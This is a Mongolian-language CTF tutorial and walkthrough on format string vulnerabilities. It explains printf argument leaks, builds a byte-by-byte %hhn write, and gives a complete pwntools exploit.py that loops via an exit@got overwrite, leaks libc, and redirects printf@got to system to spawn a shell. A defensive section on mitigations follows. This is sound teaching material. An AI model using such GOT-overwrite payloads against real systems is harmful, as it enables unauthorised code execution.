---
title: Format String Vuln 
description: printf() format string эмзэг байдал ашиглан санах ой-г унших, бичих, GOT давталт үүсгэж libc-ээр shell нээх.
---

**format string** эмзэг байдал нь `printf(user_input)` шиг хэрэглэгчийн оролтыг шууд **format string** болгон дамжуулах үед үүсдэг. Stack overflow хэрэггүй `%` тэмдэгт агуулсан оролтоор програмын санах ойг унших **(libc leak)** болон бичих **(GOT-г дарж бичих)** боломжтой.

Энэ бодлогод `win()` функц **байхгүй**. Иймээс **ret2libc**-тэй адил libc доторх `system`-ийг
дуудна. Гол санаа: `exit@got`-ийг дарж бичиж **давталт** үүсгээд, format string-ийг хэд хэдэн удаа ашиглана.

:::note[Юуны өмнө]
- [ret2text](../ret2text/); [GOT ба PLT](../../basics/got-plt/) (бид GOT дарж бичнэ), [RELRO](../../basics/protections/#relro); [ASLR](../../basics/protections/#aslr), [NX](../../basics/protections/#nx)
- [pwndbg](../../tools/gdb/) ([got](../../tools/gdb/#got--got-ийн-төлөв) команд), [pwntools](../../tools/pwntools/)
:::

## Санаа

### Зөв дуудлага: format + аргумент

`printf`-д хамгийн багадаа **хоёр зүйл** өгдөг: эхнийх нь **format string**, дараагийнх нь `%` бүрт харгалзах
**аргумент**:

```c
int x = 42;
printf("x = %d\n", x);   // аргумент 1: "x = %d\n" (format), аргумент 2: x
printf("%s", buf);       // хэрэглэгчийн оролтыг аюулгүй хэвлэх зөв арга
```

`printf` бол **variadic** функц хэдэн аргумент дамжуулсныг **мэдэх боломжгүй**. Тэрээр зөвхөн format string-ийг
уншаад `%` бүрт "дараагийн аргумент"-ыг авдаг. `%` тоо аргументын тоотой таарах эсэхийг шалгадаггүй.

### Insecure code:

```c
printf(buf);             // ганцхан аргумент нь хэрэглэгчийн оролт
```

Хэрэглэгч `buf`-д `%p %p %p` гэж бичвэл `printf` гурван аргумент байгаа гэж **итгэнэ**. Гэвч бид нэгийг ч
дамжуулаагүй. Тэгвэл `printf` тэр аргументуудыг **хаанаас** уншдаг вэ?

### Аргументууд хаанаас уншигддаг вэ

x86-64 Linux-д ([calling convention](../../basics/calling-convention/#аргумент-дамжуулах)) эхний **6 аргумент**
регистрээр, **7 дахь аргументаас** эхлэн stack-аар дамждаг:

| Аргумент | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | … |
|----------|---|---|---|---|---|---|---|---|---|
| Байрлал | `rdi` | `rsi` | `rdx` | `rcx` | `r8` | `r9` | `[rsp]` | `[rsp+8]` | … |

`rdi`-д format string өөрөө байгаа. Тэгэхээр `%p` бүр **дараагийн байрлалаас** уншина:

- **1–5 дахь `%p`** → `rsi`, `rdx`, `rcx`, `r8`, `r9`: регистрт **өмнөх кодоос үлдсэн** утга.
- **6 дахь `%p`-ээс** (= `printf`-ийн 7 дахь аргумент) → **stack**-ийг `[rsp]`, `[rsp+8]`, … дарааллаар нь.

```ansi
printf("%p %p %p %p %p %p %p %p ...")

 [1mspecifier   байрлал            юу хэвлэгдэх вэ[0m
 [33m%1$p[0m–[33m%5$p[0m   rsi … r9           регистрт үлдсэн утга
 [33m%6$p[0m        [rsp]              stack-ийн 1-р slot (8 байт)
 [33m%7$p[0m        [rsp+0x8]          stack-ийн 2-р slot
 [33m%k$p[0m        [rsp+0x8·(k−6)]    stack-ийн (k−5)-р slot
```

`printf` хэдэн ч `%p` өгсөн уншсаар л байдаг тул регистр, stack-ийн **дурын** хэсгийг харж болно. Үүнээс хоёр зүйл гарна:

- **Leak**: регистр, stack дээр үлдсэн хаягууд (libc, stack, binary доторх хаяг) хэвлэгдэнэ, тиймээс
  [ASLR](../../basics/protections/#aslr)-ийг тойрч чадна.
- **Оролтоо удирдах**: buffer ихэвчлэн stack дээр байдаг тул тодорхой нэг `%k$p` нь **бидний бичсэн оролтыг**
  хэвлэнэ. Энэ `k`-г **offset** гэнэ. Оролтод хаяг тавиад `%k$s` (тэр хаягаас унших), `%k$n` (тэр хаягт бичих)
  гэвэл `printf` тэр хаягийг аргумент гэж үзэж **дурын хаягт** хандана.

### Specifier-ууд ба примитив

| Specifier | Примитив |
|-----------|----------|
| `%p` / `%x` | Дараагийн аргументыг (регистр/stack дээрх утга) **хэвлэх** (унших) |
| `%s` | Аргументыг заагч гэж үзээд тэр хаяг дахь мөрийг хэвлэх (дурын хаяг **унших**) |
| `%n` | Одоог хүртэл хэвлэсэн тэмдэгтийн тоог аргументын заасан хаягт **бичих** (дурын хаяг **бичих**) |
| `%k$p` | `k` дахь аргументыг шууд сонгох (**positional**), жишээ нь `%6$p` = stack-ийн 1-р slot |

## Бодлого

Бүх файл [`challenges/pwn/userland/fmtstr`](https://github.com/computer-communication-security-club/ctf-wiki/tree/main/challenges/pwn/userland/fmtstr) хавтсанд байна:

| Файл | Тайлбар |
|------|---------|
| [`main.c`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/userland/fmtstr/main.c) | Эх код |
| [`fmtstr`](https://github.com/computer-communication-security-club/ctf-wiki/raw/main/challenges/pwn/userland/fmtstr/fmtstr) | Бэлэн binary |
| [`libc.so.6`](https://github.com/computer-communication-security-club/ctf-wiki/raw/main/challenges/pwn/userland/fmtstr/libc.so.6) | Challenge-ийн ашигладаг libc — **offset тооцоход хэрэгтэй** |
| [`ld-linux-x86-64.so.2`](https://github.com/computer-communication-security-club/ctf-wiki/raw/main/challenges/pwn/userland/fmtstr/ld-linux-x86-64.so.2) | Дээрх libc-ийн loader |
| [`Dockerfile`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/userland/fmtstr/Dockerfile) | Challenge сервер (deploy) |
| [`Makefile`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/userland/fmtstr/Makefile) | `make run`, `make stop` |

:::caution[libc-ийн хувилбар]
`system` зэргийн offset нь libc хувилбараас хамаарна. Challenge `libc.so.6`-оо тараадаг —
[pwninit](../../tools/pwninit/)-ээр binary-г тэр libc руу тохируулна.
:::

**Docker-ээр (сервер).** Бэлэн image GitHub (ghcr)-д байгаа. Татаж ажиллуулна:

```console
$ docker run --rm -p 1337:1337 ghcr.io/computer-communication-security-club/pwn-fmtstr:latest
```

:::caution[Spoiler]
Доорх хэсэгт бодолт байгаа. Эхлээд өөрөө оролдоод үзээрэй!
:::

## Бодолт

### 1. Эх код

```c title="main.c"
void vuln(void) {
    char buf[128];
    puts("What is your name?");
    read(0, buf, sizeof(buf) - 1);
    printf(buf);        // format string vulnerability
    puts("Bye!");
    exit(0);
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    vuln();
    return 0;
}
```

- `printf(buf)` — хэрэглэгчийн оролтыг format string болгож байна. Зөв нь `printf("%s", buf)`.
- `win()` **байхгүй**.
- `vuln` төгсгөлд `exit(0)` дуудагдана — энэ `exit`-ийн GOT entry-г дарж бичиж **давталт** үүсгэнэ.

### 2. Хамгаалалт шалгах

```console
$ checksec --file=fmtstr
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'$ORIGIN'
```

`Partial RELRO` — GOT бичигдэнэ. `No PIE` — GOT, `vuln`-ийн хаяг тогтмол. `vuln`-ийг disassemble хийвэл:

```ansi
[1;31mpwndbg>[0m disassemble vuln
Dump of assembler code for function vuln:
   [34m0x00000000004011b6[0m <+0>:	[32mendbr64[0m
   [34m0x00000000004011ba[0m <+4>:	[32mpush   [0m[31mrbp[0m
   [34m0x00000000004011bb[0m <+5>:	[32mmov    [0m[31mrbp[0m,[31mrsp[0m
   [34m0x00000000004011be[0m <+8>:	[32madd    [0m[31mrsp[0m,[34m0xffffffffffffff80[0m
   [34m0x00000000004011c2[0m <+12>:	[32mlea    [0m[31mrax[0m,[[31mrip[0m[34m+[0m[34m0xe3b[0m][90m        # [0m[90m0x402004[0m
   [34m0x00000000004011c9[0m <+19>:	[32mmov    [0m[31mrdi[0m,[31mrax[0m
   [34m0x00000000004011cc[0m <+22>:	[32mcall   [0m[34m0x401080[0m <[33mputs@plt[0m>
   [34m0x00000000004011d1[0m <+27>:	[32mlea    [0m[31mrax[0m,[[31mrbp[0m[34m-[0m[34m0x80[0m]
   [34m0x00000000004011d5[0m <+31>:	[32mmov    [0m[31medx[0m,[34m0x7f[0m
   [34m0x00000000004011da[0m <+36>:	[32mmov    [0m[31mrsi[0m,[31mrax[0m
   [34m0x00000000004011dd[0m <+39>:	[32mmov    [0m[31medi[0m,[34m0x0[0m
   [34m0x00000000004011e2[0m <+44>:	[32mcall   [0m[34m0x4010a0[0m <[33mread@plt[0m>
   [34m0x00000000004011e7[0m <+49>:	[32mlea    [0m[31mrax[0m,[[31mrbp[0m[34m-[0m[34m0x80[0m]
   [34m0x00000000004011eb[0m <+53>:	[32mmov    [0m[31mrdi[0m,[31mrax[0m
   [34m0x00000000004011ee[0m <+56>:	[32mmov    [0m[31meax[0m,[34m0x0[0m
   [34m0x00000000004011f3[0m <+61>:	[32mcall   [0m[34m0x401090[0m <[33mprintf@plt[0m>
   [34m0x00000000004011f8[0m <+66>:	[32mlea    [0m[31mrax[0m,[[31mrip[0m[34m+[0m[34m0xe18[0m][90m        # [0m[90m0x402017[0m
   [34m0x00000000004011ff[0m <+73>:	[32mmov    [0m[31mrdi[0m,[31mrax[0m
   [34m0x0000000000401202[0m <+76>:	[32mcall   [0m[34m0x401080[0m <[33mputs@plt[0m>
   [34m0x0000000000401207[0m <+81>:	[32mmov    [0m[31medi[0m,[34m0x0[0m
   [34m0x000000000040120c[0m <+86>:	[32mcall   [0m[34m0x4010c0[0m <[33mexit@plt[0m>
End of assembler dump.
```

`printf(buf)` (`<+61>`)-ийн дараа `puts("Bye!")` (`<+76>`), эцэст нь `exit` (`<+86>`) дуудагдана. Эдгээрийн
GOT entry бүгд дарж бичих боломжтой.

### 3. Stack унших ба libc leak

`AAAAAAAA` дараа нь хэдэн `%p`:

```console
$ ./fmtstr
What is your name?
AAAAAAAA %p %p %p %p %p %p
AAAAAAAA 0x7ffd7ae1d6f0 0x1b 0x7a4efb4a03e6 (nil) (nil) 0x4141414141414141
```

Хэвлэгдсэн утга бүрийг харгалзах байрлалтай нь тааруулбал:

```ansi
 [1mspecifier   байрлал      хэвлэгдсэн утга         юу вэ[0m
 [33m%1$p[0m        rsi          [34m0x7ffd7ae1d6f0[0m          stack хаяг
 [33m%2$p[0m        rdx          [34m0x1b[0m                    регистрт үлдсэн утга
 [33m%3$p[0m        rcx          [1;31m0x7a4efb4a03e6[0m          [1;31mlibc хаяг[0m ← libc leak
 [33m%4$p[0m        r8           [34m(nil)[0m                   0
 [33m%5$p[0m        r9           [34m(nil)[0m                   0
 [33m%6$p[0m        [rsp]        [1;32m0x4141414141414141[0m      [1;32m"AAAAAAAA"[0m ← buf-ийн эхний 8 байт
```

- **6 дахь** `%p` = `0x4141414141414141` — бидний оролт. Disassembly-д `buf = rbp-0x80`, `add rsp,-0x80` тул
  `buf` яг `rsp` дээр, өөрөөр хэлбэл stack-ийн 1-р slot-д байна. **offset = 6**.
- **3 дахь** `%p` = `0x7a4efb4a03e6` — libc доторх хаяг (`read`-ийн syscall wrapper-ийн буцах хаяг,
  `__syscall_cancel+166`). gdb-ээр нэг удаа `leak − libc_base`-ийг олоход энэ offset нь **`0xa03e6`**:

```python
io.sendlineafter(b'name?\n', b'%3$p')
libc.address = int(io.recvline(), 16) - 0xa03e6     # libc base
```

:::note[PIE идэвхтэй бол]
Энэ binary **No PIE** тул `vuln` болон GOT-ийн хаяг тогтмол. PIE идэвхтэй бол эдгээр санамсаргүй болох ч
libc-тэй яг адил аргаар шийднэ:

1. `%p`-ээр stack дээрх **binary доторх хаягийг** (жишээ нь хадгалсан буцах хаяг) leak хийнэ.
2. `exe.address = leak - known_offset` гэж **binary base**-ийг тооцно.

Ингэснээр libc base, binary base хоёулаа мэдэгдэж, exploit-ийн бусад хэсэг өөрчлөгдөхгүй.
:::

### 4. exit@got → vuln: давталт үүсгэх

`printf` ганц удаа дуудагддаг тул leak болон GOT бичилтийг **нэг format string дотор хослуулж чадахгүй**
(leak-ийн хэвлэлт `%n`-ийн тооллыг эвдэнэ). Бодолт: `vuln` төгсгөлийн `exit()`-ийг өөрсдийн ашигт болгох.

`exit@got`-ийг `vuln`-ийн хаягаар дарж бичвэл `exit()` дуудагдахад `vuln` руу буцаж, format string **дахин**
ажиллана. Ингэснээр хэдэн ч удаа дайрах боломжтой болно:

```python
io.sendlineafter(b'name?\n', fmtstr_payload(6, {exe.got.exit: exe.sym.vuln}))
```

<details>
<summary><strong><code>%n</code>-ээр payload-ийг гараар бичих</strong> (fmtstr_payload юу хийдэг вэ)</summary>

`%n` нь **одоог хүртэл хэвлэсэн тэмдэгтийн тоог** аргументын заасан хаягт бичдэг. Өөрөөр хэлбэл
**бичих утга = хэвлэсэн тэмдэгтийн тоо**. Энэ тоог `%<N>c`-ээр хянана: нэг тэмдэгтийг `N` өргөнтэй хэвлэдэг тул
яг `N` тэмдэгт гарна.

**Асуудал:** `0x4011b6` гэх мэт бүтэн хаягийг нэг `%n`-ээр бичихэд ≈ 4 сая тэмдэгт хэвлэх хэрэгтэй.

**Бодолт:** бичих хэмжээг багасгаж, хаягийг **байт байтаар** бичнэ:

| Specifier | Бичих хэмжээ |
|-----------|--------------|
| `%n` | 4 байт |
| `%hn` | 2 байт |
| `%hhn` | **1 байт** (`тоо & 0xff`) |

Бидэнд `exit@got` (`0x404020`)-д `vuln` (`0x4011b6`) бичих хэрэгтэй. Little-endian тул байтууд нь `b6 11 40 00 …`.
`exit@got` нь lazy binding-ийн улмаас эхлээд PLT руу заадаг тул дээд байтууд нь аль хэдийн `00`. Тиймээс зөвхөн
доод **3 байтыг** бичихэд хангалттай:

| Хаяг | Бичих байт |
|------|------------|
| `0x404020` | `0xb6` |
| `0x404021` | `0x11` |
| `0x404022` | `0x40` |

Гурван дүрэм:

1. **Хаягуудыг payload-ийн төгсгөлд** тавина. Хаягт `\x00` байт байдаг ба `printf` эхний `\x00` дээр зогсдог тул
   format директивүүд бүгд түүнээс өмнө байх ёстой.
2. **Байтуудыг өсөх дарааллаар** бичнэ (тоолол зөвхөн нэмэгддэг): `0x11` → `0x40` → `0xb6`.
3. Хаяг бүрийг **positional** (`%k$hhn`)-ээр заана. Оролт offset 6-д байгаа тул format хэсгийг яг **40 байт**
   (5 slot: 6–10) болгон нөхвөл гурван хаяг 11, 12, 13-р slot-д буух тул `%11$`, `%12$`, `%13$` гэж заана.

```python
from pwn import p64

payload  = b'%17c%12$hhn'    # 17 тэмдэгт хэвлээд 0x404021 <- 0x11
payload += b'%47c%13$hhn'    # +47 = нийт 64 (0x40), 0x404022 <- 0x40
payload += b'%118c%11$hhn'   # +118 = нийт 182 (0xb6), 0x404020 <- 0xb6
payload  = payload.ljust(40, b'A')   # format хэсгийг 40 байт болгож нөхнө
payload += p64(0x404020) + p64(0x404021) + p64(0x404022)   # slot 11, 12, 13
```

Энэ гарын payload дээрх `fmtstr_payload(6, {exe.got.exit: exe.sym.vuln})`-тэй яг ижил үр дүн өгнө — `exit@got`-ийг
`0x4011b6` болгоно. `fmtstr_payload` нь энэ бүх тооцоог (байтын дараалал, өргөн, slot, зэрэгцүүлэлт) автоматаар хийдэг.

</details>

gdb-ээр баталгаажуулъя — `exit@got` нь `vuln` (`0x4011b6`) болсон:

```console
pwndbg> break *0x40120c             # exit() дуудлагын өмнө
pwndbg> run < payload
pwndbg> p/x *(long*)0x404020        # exit@got
$1 = 0x4011b6                       # = vuln
```

Payload илгээсний дараа программ `Bye!` хэвлээд `exit()` → `vuln` → дахин `What is your name?` гэж асууна —
давталт үүслээ.

### 5. printf@got → system ба shell

Давталт байгаа тул одоо:

1. **libc base** leak хийнэ (3-р алхам).
2. `printf@got`-ийг `system`-ийн хаягаар дарж бичнэ:

   ```python
   io.sendlineafter(b'name?\n', fmtstr_payload(6, {exe.got.printf: libc.sym.system}))
   ```

3. Дараагийн давталтад `printf(buf)` нь үнэндээ **`system(buf)`** болсон тул `"/bin/sh"` илгээхэд shell нээгдэнэ:

   ```python
   io.sendlineafter(b'name?\n', b'/bin/sh\x00')
   ```

### 6. Exploit

Бүтэн [exploit.py](../../tools/pwntools/#pwn-template) (тодруулсан мөрүүд):

```python title="exploit.py" ins={40-59}
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './fmtstr')
libc = ELF('./libc.so.6')   # challenge-тэй хамт ирсэн libc

host = args.HOST or 'localhost'
port = int(args.PORT or 1337)


def start_local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

def start_remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return start_local(argv, *a, **kw)
    else:
        return start_remote(argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

# -- Exploit goes here --

offset = 6
LEAK_OFFSET = 0xa03e6       # %3$p (__syscall_cancel+166)-ийн libc base-ээс зай (gdb-ээр нэг удаа олов)

io = start()

# --- 1-р шат: exit@got -> vuln. exit() дуудагдахад vuln руу буцаж ДАВТАЛТ үүснэ ---
io.sendlineafter(b'name?\n', fmtstr_payload(offset, {exe.got.exit: exe.sym.vuln}))

# --- 2-р шат: libc хаяг leak ---
io.sendlineafter(b'name?\n', b'%3$p')
libc.address = int(io.recvline(), 16) - LEAK_OFFSET
log.success(f'libc = {hex(libc.address)}')

# --- 3-р шат: printf@got -> system ---
io.sendlineafter(b'name?\n', fmtstr_payload(offset, {exe.got.printf: libc.sym.system}))

# --- 4-р шат: printf(buf) == system(buf). "/bin/sh" илгээж shell нээнэ ---
io.sendlineafter(b'name?\n', b'/bin/sh\x00')

io.interactive()
```

Дөрвөн шат (давталт → leak → `printf@got` дарах → `/bin/sh`) дараалан гүйцэтгэгдэж shell нээгдэнэ:

```console
$ ./exploit.py LOCAL
[+] libc = 0x745c34800000
[*] Switching to interactive mode
$ id
uid=1001(agent) gid=1001(agent) ...
$ cat flag.txt
FLAG{f0rmat_str1ng_g0t_0verwrite}
```

```console
$ ./exploit.py HOST=ctf.example.com PORT=31337
```

:::tip
Leak хийсэн хаяг дотор `\x0a` (newline) байт тохиолдвол `recvline` таслана. Тийм үед дахин ажиллуулаарай.
:::

## Хамгаалалт

- **Format string-ийг хэзээ ч хувьсагчаар бүү дамжуул.** `printf(buf)` биш, `printf("%s", buf)`. Энэ ганц дүрэм
  format string эмзэг байдлыг бүрэн арилгана.
- Compiler анхааруулдаг: `gcc -Wformat -Wformat-security` нь `format not a string literal` анхааруулга өгнө.
- **Full RELRO** (`-Wl,-z,relro,-z,now`) — GOT-ийг зөвхөн унших болгож `exit@got`, `printf@got` дарахыг хаана.
- PIE + ASLR — GOT, кодын хаягийг таахад хэцүү болгоно.

## Эх сурвалж

- [CTF Wiki — Format String Vulnerability](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/fmtstr-intro/)
- [ir0nstone — Format String](https://ir0nstone.gitbook.io/notes/binexp/stack/format-string)
- [pwntools — fmtstr_payload](https://docs.pwntools.com/en/stable/fmtstr.html)
- [Phrack #59 — Advances in Format String Exploitation](https://phrack.org/issues/59/advances-in-format-string-exploitation) (gera & riq)
